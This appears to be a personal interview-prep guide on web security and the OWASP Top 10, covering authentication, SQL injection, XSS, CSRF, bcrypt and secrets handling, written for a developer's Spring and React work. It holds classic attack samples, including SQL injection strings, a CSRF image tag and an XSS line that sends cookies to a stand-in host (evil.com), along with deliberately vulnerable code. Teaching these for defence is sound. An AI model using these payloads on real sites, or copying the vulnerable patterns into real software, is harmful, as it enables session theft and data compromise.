# Web Security & OWASP

> **This is Om's home turf.** You build secure APIs with RBAC, JWT, and Spring
> Security for confidential pharma data. This file makes sure you can *talk*
> about security as confidently as you *build* it. Lean into your real work in
> every answer.

---

## Why security matters (especially for you)

You handle **confidential pharma data** in your DMS/WMS/TMS. A breach there
isn't just embarrassing — it can mean regulatory violations (HIPAA-style data
rules), leaked patient/inventory data, and real harm. Security isn't a feature
you bolt on; it's a property of the whole system.

> **Interview framing:** *"Because my systems handle sensitive pharma data, I
> treat security as a first-class concern — authentication, authorization,
> input validation, and least privilege are designed in, not patched on."*

---

## 🎤 ⭐ Authentication vs Authorization (recap, tie to your JWT/RBAC)

These two words sound alike but mean different things. Memorize this:

- **Authentication (AuthN)** = **Who are you?** Verifying identity.
  *Example: logging in with email + password, then issuing a JWT.*
- **Authorization (AuthZ)** = **What are you allowed to do?** Checking
  permissions.
  *Example: RBAC — an `ADMIN` can delete a shipment; a `VIEWER` cannot.*

```
 ┌─────────────────────────────────────────────────────────┐
 │  AUTHENTICATION              AUTHORIZATION                │
 │  "Prove who you are"   →     "What can you access?"       │
 │  Login → issue JWT     →     Check role/permission (RBAC) │
 │  Identity                    Permissions                  │
 └─────────────────────────────────────────────────────────┘
```

**Your real flow:** User logs in → Spring Security verifies credentials →
issues a **JWT** containing the user's roles → on each request, the JWT is
validated (AuthN) → **RBAC** checks whether that role may hit the endpoint
(AuthZ).

```java
// Authorization in Spring Security — RBAC in action
@PreAuthorize("hasRole('ADMIN')")
@DeleteMapping("/shipments/{id}")
public void deleteShipment(@PathVariable Long id) { ... }
```

> **One-liner:** *"Authentication is proving who you are; authorization is what
> you're allowed to do. In my system, JWT handles authentication and RBAC
> handles authorization."*

---

## 🎤 ⭐⭐ The OWASP Top 10

**What is OWASP?** The *Open Worldwide Application Security Project* — a nonprofit
that publishes the **Top 10** most critical web security risks. It's the
industry-standard checklist. Knowing it signals you take security seriously.

Below: each risk in **plain language**, an **example**, and **how to prevent
it**.

---

### 1. Injection (SQL Injection deep-dive) ⭐

**Plain idea:** The attacker sends *malicious input* that your app accidentally
treats as *code/commands* instead of data. The classic is **SQL Injection**.

**Vulnerable code (NEVER do this — string concatenation):**

```java
// ❌ DANGEROUS: user input glued directly into SQL
String sql = "SELECT * FROM users WHERE email = '" + email + "'";
statement.execute(sql);
```

If the attacker types this as the "email":

```
' OR '1'='1
```

The query becomes:

```sql
SELECT * FROM users WHERE email = '' OR '1'='1'
```

`'1'='1'` is always true → **returns every user**. Worse inputs can delete
tables (`'; DROP TABLE users; --`) or bypass login.

**The fix — parameterized queries (prepared statements):**

The database treats `?` strictly as *data*, never as SQL. Input can never
"break out" and become code.

```java
// ✅ SAFE: parameterized query
String sql = "SELECT * FROM users WHERE email = ?";
PreparedStatement ps = conn.prepareStatement(sql);
ps.setString(1, email);   // email is ALWAYS data, never code
ResultSet rs = ps.executeQuery();
```

**With JPA / Spring Data (what you actually use):**

```java
// ✅ Safe — Spring Data derived query, parameterized under the hood
Optional<User> findByEmail(String email);

// ✅ Safe — JPQL with a named parameter (NOT string concatenation)
@Query("SELECT u FROM User u WHERE u.email = :email")
Optional<User> lookup(@Param("email") String email);
```

> **In an interview:** *"I never concatenate user input into queries. With
> Spring Data JPA, queries are parameterized, so input is always treated as data
> — that prevents SQL injection."*

---

### 2. Broken Authentication

**Plain idea:** Weak login lets attackers impersonate users — e.g. allowing
weak passwords, no lockout on brute force, session tokens that never expire, or
credentials in the URL.

**Prevent:**
- Strong password policies + **bcrypt** hashing (see below).
- **Rate limiting / lockout** on repeated failed logins.
- Short-lived **JWTs** with expiry; secure session handling.
- Multi-factor authentication where possible.

*Your tie-in:* JWTs with expiration + Spring Security's authentication
filters.

---

### 3. Sensitive Data Exposure

**Plain idea:** Sensitive data (passwords, tokens, patient info) is exposed
because it's stored or transmitted insecurely — e.g. plaintext passwords, no
HTTPS, data unencrypted at rest.

**Prevent:**
- **HTTPS/TLS** everywhere (encrypt in transit).
- **Hash** passwords (bcrypt) — never store them recoverable.
- Encrypt sensitive data at rest.
- Don't log secrets or return them in API responses.

*Your tie-in:* Confidential pharma data → encrypt in transit + at rest, never
leak it in logs or responses.

---

### 4. XML External Entities (XXE)

**Plain idea:** If your app parses XML and the parser allows "external
entities," an attacker can make it read local files (e.g. `/etc/passwd`) or hit
internal systems.

**Prevent:** Disable external entity/DTD processing in your XML parser; prefer
JSON; keep parsers patched. (Less relevant if you're JSON-only — but know the
concept.)

---

### 5. Broken Access Control (tie to RBAC) ⭐

**Plain idea:** Authenticated users can do things they **shouldn't** — accessing
other people's data or admin functions. This is the #1 risk in recent OWASP
lists.

**Classic example — IDOR (Insecure Direct Object Reference):**

```
GET /api/orders/1001   ← my order ✅
GET /api/orders/1002   ← someone ELSE's order — and the server returns it ❌
```

The server checked *authentication* (you're logged in) but not *authorization*
(is this order *yours*?).

**Prevent:**
- Enforce **RBAC** on every endpoint (`@PreAuthorize`).
- **Check ownership**, not just role: does this user own this resource?
- **Deny by default** — explicitly allow, don't implicitly permit.

```java
// ✅ Check role AND ownership
@PreAuthorize("hasRole('USER')")
@GetMapping("/orders/{id}")
public Order getOrder(@PathVariable Long id, Authentication auth) {
    Order order = orderService.find(id);
    if (!order.getOwner().equals(auth.getName())) {
        throw new AccessDeniedException("Not your order");
    }
    return order;
}
```

> **Your tie-in:** *"My RBAC restricts endpoints by role, and I also verify
> resource ownership to prevent IDOR — a logged-in user can't reach another
> user's records just by changing an ID."*

---

### 6. Security Misconfiguration

**Plain idea:** Insecure defaults left in place — default passwords, verbose
error messages leaking stack traces, debug mode on in prod, unused open ports,
overly permissive CORS.

**Prevent:**
- Harden configs; disable debug/verbose errors in production.
- Remove default accounts/passwords.
- Apply least-privilege everywhere; close unused ports.
- Add **security headers** (see below).

---

### 7. Cross-Site Scripting (XSS) ⭐

**Plain idea:** The attacker injects **malicious JavaScript** that runs in
*another user's browser*. Since it's your site's script context, it can steal
cookies/JWTs, hijack sessions, or deface the page. Relevant to your **React**
work.

**Three types:**

| Type        | How |
|-------------|-----|
| **Stored**  | Malicious script saved in your DB (e.g. a comment), served to every viewer. Most dangerous. |
| **Reflected** | Script bounced off the server via a URL/param and reflected back into the page. |
| **DOM-based** | Script injected purely client-side by unsafe JS manipulating the DOM. |

**Vulnerable example:**

```jsx
// ❌ DANGEROUS in React — renders raw HTML from user input
<div dangerouslySetInnerHTML={{ __html: userComment }} />
```

If `userComment` is `<script>fetch('evil.com?c='+document.cookie)</script>`,
it executes in the victim's browser and steals their session.

**The fix — escape/sanitize output:**
- **React escapes by default** — `{userComment}` renders it as *text*, not HTML.
  So just **don't use `dangerouslySetInnerHTML`** with untrusted input.
- If you must render HTML, **sanitize** it first (e.g. **DOMPurify**).
- Validate/encode input on the server too.

```jsx
// ✅ Safe — React auto-escapes; the script shows as plain text
<div>{userComment}</div>

// ✅ If HTML is truly required, sanitize first
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(userComment) }} />
```

> **Your tie-in:** *"In React I rely on its default escaping and avoid
> `dangerouslySetInnerHTML` with untrusted data; if raw HTML is unavoidable I
> sanitize with DOMPurify."*

---

### 8. Insecure Deserialization

**Plain idea:** If your app deserializes untrusted data into objects, a crafted
payload can trigger code execution or tampering.

**Prevent:** Avoid native Java serialization of untrusted input; use safe
formats (JSON) with strict typing; validate before deserializing; keep
libraries patched.

---

### 9. Using Components with Known Vulnerabilities

**Plain idea:** You're only as secure as your weakest dependency. An outdated
library with a known CVE (e.g. Log4Shell) is an open door — even if *your* code
is perfect.

**Prevent:**
- Keep dependencies updated.
- Use scanners: `npm audit`, **OWASP Dependency-Check**, GitHub Dependabot,
  Snyk.
- Remove unused dependencies.

---

### 10. Insufficient Logging & Monitoring

**Plain idea:** If you don't log security events (failed logins, access denials,
anomalies), you won't *detect* a breach — attackers go unnoticed for months.

**Prevent:**
- Log auth failures, access-control denials, and suspicious activity.
- Monitor/alert on anomalies.
- **But never log secrets** (passwords, tokens, full card numbers).

---

## 🎤 ⭐ CSRF (Cross-Site Request Forgery)

**Plain idea:** A logged-in user is **tricked** into making a request they
didn't intend, and the browser **automatically attaches their cookies**, so the
server thinks it's legitimate.

**How the attack works:**

```
 1. You log into bank.com → browser stores a session COOKIE 🍪
 2. Without logging out, you visit evil.com
 3. evil.com secretly contains:
        <img src="https://bank.com/transfer?to=attacker&amount=5000">
 4. Your browser AUTOMATICALLY sends the request to bank.com
    WITH your bank cookie attached 🍪
 5. bank.com sees a valid cookie → "looks legit" → transfers money 💸
```

The attacker never *steals* your cookie — they **abuse** the browser's habit of
auto-sending cookies on every request to a domain.

**The fixes:**

1. **CSRF tokens (synchronizer token).** The server embeds a secret, random
   token in your form/page. A real request includes it; evil.com can't know it.
   ```
   Server → page with hidden token "x7Kq..." → request must echo it back
   evil.com can't read your bank.com page → can't supply the token → blocked ✅
   ```

2. **SameSite cookies.** Tell the browser *not* to send the cookie on
   cross-site requests:
   ```
   Set-Cookie: session=abc; HttpOnly; Secure; SameSite=Strict
   ```
   `SameSite=Strict`/`Lax` means the cookie won't ride along with requests
   originating from another site — killing the attack at the source.

**🎤 JWT vs cookie implications (important nuance):**

- **CSRF is a problem for *cookie-based* auth**, because cookies are sent
  *automatically* by the browser.
- If your JWT is stored in `localStorage` and sent via an
  `Authorization: Bearer <token>` **header**, the browser does **not** send it
  automatically → **CSRF is largely a non-issue** for that flow.
- **BUT** `localStorage` tokens are readable by JavaScript → **vulnerable to
  XSS** (a script can steal the token).

So there's a trade-off:

| Storage              | CSRF risk | XSS risk |
|----------------------|-----------|----------|
| Cookie (auto-sent)   | Yes → need CSRF tokens / SameSite | Lower if `HttpOnly` |
| `localStorage` + header | No (not auto-sent) | Higher (JS can read it) |

> **Your tie-in:** *"My APIs use JWTs sent in the Authorization header, so
> they're not automatically attached like cookies — that sidesteps CSRF. The
> trade-off is XSS, so I'm careful with output escaping and consider HttpOnly
> cookies where appropriate."*

---

## Other Must-Knows

### 🎤 Password hashing — bcrypt & salting (why never plaintext/MD5)

**Never store passwords as plaintext.** If the DB leaks, every password is
exposed (and people reuse passwords everywhere).

**Why not MD5/SHA?** They're *fast* — attackers can try **billions** of guesses
per second, and identical passwords produce identical hashes (rainbow tables).

**Hashing vs encryption:** Hashing is **one-way** (can't reverse). You never
"decrypt" a password — you hash the login attempt and compare hashes.

**Salt** = a random value added to each password before hashing, so two users
with the same password get **different** hashes (defeats rainbow tables).

**bcrypt** is the right tool: it's **deliberately slow** and **salts
automatically**, making brute force impractical.

```java
// Spring Security — BCryptPasswordEncoder
BCryptPasswordEncoder enc = new BCryptPasswordEncoder();
String hash = enc.encode(rawPassword);      // store THIS, salt is built in
boolean ok  = enc.matches(rawPassword, hash); // verify on login
```

> **One-liner:** *"Passwords are hashed with bcrypt, which salts automatically
> and is intentionally slow — so even if the DB leaks, the passwords are
> impractical to crack. Plaintext and fast hashes like MD5 are unacceptable."*

---

### HTTPS / TLS

Encrypts data **in transit** so attackers on the network can't read or tamper
with it (no man-in-the-middle reading passwords/tokens). Always use HTTPS;
redirect HTTP → HTTPS. TLS also authenticates the server via certificates.

---

### 🎤 Secrets management (tie to your payment & Instagram API keys)

**Never commit secrets to git** — API keys, DB passwords, JWT signing keys. Once
pushed, they live in history forever and bots scan public repos within minutes.

For project **postER** you have **Dodo payment keys** and **Instagram API keys** —
exactly the kind of secrets that must never be hardcoded.

**Do this instead:**
- Keep secrets in **environment variables** / a `.env` file that is **`.gitignore`d**.
- Use a **secrets manager** in production (AWS Secrets Manager, Vault, GitHub
  Actions secrets).
- Rotate keys if ever exposed.

```java
// ✅ Read from environment, never hardcode
@Value("${DODO_API_KEY}")
private String dodoApiKey;
```

```
# .gitignore
.env
*.pem
application-secrets.properties
```

> **In an interview:** *"My payment and Instagram API keys live in environment
> variables, never in the codebase, and `.env` is gitignored. In production I'd
> use a secrets manager and rotate keys."*

---

### CORS as a security topic

**CORS (Cross-Origin Resource Sharing)** controls **which other websites'
JavaScript may call your API**. Browsers block cross-origin calls by default;
CORS is how you explicitly allow specific trusted origins.

**Security angle:** Don't use `Access-Control-Allow-Origin: *` on
authenticated/sensitive APIs — that lets *any* site call your API. Whitelist
only your known frontends.

```java
// ✅ Allow only your frontend, not everyone
@CrossOrigin(origins = "https://app.mypharma.com")
```

> Note: CORS is a *browser* protection, not a substitute for server-side
> authentication. It limits browser JS, not direct API calls.

---

### Rate limiting

Cap how many requests a client can make in a window. Stops **brute-force**
logins, **credential stuffing**, scraping, and DoS. E.g. "max 5 login attempts
per minute per IP." (Bucket4j, API gateway, or a filter.)

---

### Input validation (server-side ALWAYS)

**Never trust the client.** Client-side validation is for UX only — attackers
bypass the UI and hit your API directly. **Always validate on the server.**

```java
// Bean Validation in Spring
public class UserDto {
    @Email                          private String email;
    @Size(min = 8)                  private String password;
    @NotBlank                       private String name;
}
// @Valid on the controller param triggers validation
```

> **Rule:** Validate type, length, format, and range on the server, every time.

---

### Principle of Least Privilege

Give every user, service, and DB account **only the permissions it needs** —
nothing more. Your app's DB user shouldn't be a superuser; it should only
read/write the tables it uses. If something is compromised, the blast radius is
small. (This is the philosophy behind your RBAC roles, too.)

---

### Security headers

HTTP response headers that harden the browser's behavior:

| Header | What it does |
|--------|--------------|
| `Content-Security-Policy` | Restricts which scripts can run → mitigates XSS. |
| `Strict-Transport-Security` (HSTS) | Forces HTTPS only. |
| `X-Content-Type-Options: nosniff` | Stops MIME-type sniffing. |
| `X-Frame-Options: DENY` | Prevents clickjacking (no embedding in iframes). |

Spring Security adds several of these by default.

---

## 🎤 How to discuss security confidently in an interview

You already do this work — frame it as a system, not buzzwords:

> *"Security is central to my pharma systems because the data is confidential. I
> use Spring Security with JWT for authentication and RBAC for authorization,
> and I also enforce resource ownership to prevent IDOR. Input is validated on
> the server and queries are parameterized through JPA, so SQL injection isn't
> possible. Passwords are bcrypt-hashed with salts. Secrets like my payment and
> Instagram API keys live in environment variables, never in git. I follow least
> privilege across roles and the database, and I think about the OWASP Top 10 —
> injection, broken access control, XSS, and CSRF — as a checklist when I design
> endpoints."*

That single paragraph hits AuthN/AuthZ, OWASP, hashing, secrets, and least
privilege — all grounded in your real work. **Memorize the shape of it.**

---

## ⚡ Rapid-Fire Q&A

**Q: Authentication vs authorization?**
A: Authentication = who you are (login/JWT); authorization = what you're allowed
to do (RBAC).

**Q: What is OWASP?**
A: A nonprofit that publishes the Top 10 most critical web security risks — the
industry checklist.

**Q: What is SQL injection?**
A: Malicious input treated as SQL code, letting an attacker read/alter/delete
data or bypass login.

**Q: How do you prevent SQL injection?**
A: Parameterized queries / prepared statements — input is always treated as
data. With JPA, queries are parameterized.

**Q: Why is `' OR '1'='1` dangerous?**
A: It makes the WHERE clause always true, returning or bypassing everything.

**Q: What is broken access control / IDOR?**
A: A logged-in user accessing resources they shouldn't, e.g. changing an ID in
the URL to read someone else's data.

**Q: How do you prevent IDOR?**
A: Check resource ownership (not just role), enforce RBAC, and deny by default.

**Q: What is XSS?**
A: Injecting malicious JavaScript that runs in another user's browser, stealing
cookies/tokens or hijacking sessions.

**Q: Stored vs reflected vs DOM XSS?**
A: Stored = saved in the DB and served to all; reflected = bounced off a
URL/param; DOM = injected purely client-side by unsafe JS.

**Q: How do you prevent XSS in React?**
A: Rely on React's default escaping, avoid `dangerouslySetInnerHTML` with
untrusted data, and sanitize with DOMPurify if raw HTML is needed.

**Q: What is CSRF?**
A: Tricking a logged-in user's browser into sending an unintended request, with
cookies auto-attached so it looks legitimate.

**Q: How do you prevent CSRF?**
A: CSRF tokens and `SameSite` cookies (and don't rely on auto-sent cookies for
state-changing requests).

**Q: Why is JWT-in-header less prone to CSRF?**
A: The browser doesn't auto-send Authorization headers like it does cookies — so
forged cross-site requests lack the token.

**Q: Then what's the downside of storing JWT in localStorage?**
A: It's readable by JavaScript, so it's vulnerable to XSS.

**Q: Why never store passwords in plaintext?**
A: A DB leak exposes every password instantly; people reuse passwords.

**Q: Why not MD5/SHA for passwords?**
A: They're too fast (billions of guesses/sec) and unsalted hashes enable rainbow
tables.

**Q: What is a salt?**
A: Random data added per password so identical passwords get different hashes,
defeating rainbow tables.

**Q: Why bcrypt?**
A: It's deliberately slow and salts automatically, making brute force
impractical.

**Q: Hashing vs encryption for passwords?**
A: Hashing is one-way — you compare hashes, never decrypt. Encryption is
reversible and wrong for passwords.

**Q: What does HTTPS/TLS protect?**
A: Data in transit — preventing eavesdropping and man-in-the-middle tampering.

**Q: Where should API keys live?**
A: Environment variables / secrets managers — never committed to git.

**Q: What if a secret gets pushed to git?**
A: It's compromised — rotate it immediately; it stays in history forever.

**Q: What is CORS, security-wise?**
A: Controls which origins' browser JS can call your API; never use `*` for
sensitive endpoints — whitelist trusted origins.

**Q: Why server-side input validation?**
A: Clients can be bypassed; attackers hit the API directly, so the server must
always validate.

**Q: What is least privilege?**
A: Give each user/service/DB account only the permissions it needs, limiting
breach blast radius.

**Q: What is rate limiting good for?**
A: Stopping brute-force logins, credential stuffing, scraping, and DoS.

**Q: Name two security headers and their purpose.**
A: `Content-Security-Policy` mitigates XSS; `Strict-Transport-Security` forces
HTTPS.

**Q: Why log security events — and what NOT to log?**
A: To detect breaches (failed logins, access denials); never log secrets like
passwords or tokens.

**Q: Why keep dependencies updated?**
A: Known-vulnerable components (CVEs) are an open door regardless of your own
code; scan with npm audit/Dependabot/Snyk.
